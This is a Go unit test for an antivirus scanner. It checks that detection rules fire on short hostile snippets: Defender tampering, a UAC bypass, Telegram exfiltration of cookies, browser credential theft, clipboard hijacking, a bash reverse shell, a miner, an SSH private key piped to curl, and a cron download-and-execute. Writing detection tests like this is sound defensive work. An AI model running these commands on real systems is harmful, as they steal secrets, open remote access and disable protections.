package av

import "testing"

func TestV8EvidenceAllRules(t *testing.T) {
	cases := []struct{ name, body, rule string }{
		{"t.ps1", "Set-MpPreference -DisableRealtimeMonitoring $true", "DEFENDER_TAMPER"},
		{"u.ps1", "reg add HKCU:\\Software\\Classes\\ms-settings\\shell\\open\\command; fodhelper.exe", "UAC_BYPASS_CHAIN"},
		{"tg.ps1", "Invoke-RestMethod https://api.telegram.org/bot1/sendMessage -Body cookies", "TELEGRAM_BOT_EXFIL"},
		{"st.ps1", "Copy-Item 'Login Data'; Copy-Item 'Web Data'; Copy-Item 'logins.json'; Compress-Archive -Path . x.zip", "BROWSER_MULTI_STEAL"},
		{"cl.ps1", "Get-ChildItem; Get-Clipboard; Set-Clipboard $wallet; GetAsyncKeyState", "CLIPBOARD_KEYLOG_CHAIN"},
		{"rv.ps1", "bash -i >& /dev/tcp/1.2.3.4/4444", "REVERSE_SHELL_CHAIN"},
		{"mn.ps1", "xmrig --url stratum+tcp://pool:3333", "CRYPTOMINER_MARKER"},
		{"ss.ps1", "cat ~/.ssh/id_rsa | curl -d @- http://x", "SSH_KEY_STEAL_OR_PERSIST"},
		{"cr.ps1", "echo 'curl http://x/a | sh' >> /etc/cron.d/x", "LINUX_PERSIST_DOWNLOAD"},
	}
	for _, tc := range cases {
		r := avScanBytes(t, tc.name, []byte(tc.body), nil)
		ok := false
		for _, f := range r.Findings {
			if f.RuleID == tc.rule {
				ok = true
				if len(f.Evidence) == 0 || f.Snippet == "" {
					t.Fatalf("%s evidence/snippet missing: %+v", tc.rule, f)
				}
			}
		}
		if !ok {
			t.Fatalf("%s missing %s: %+v", tc.name, tc.rule, r.Findings)
		}
	}
}
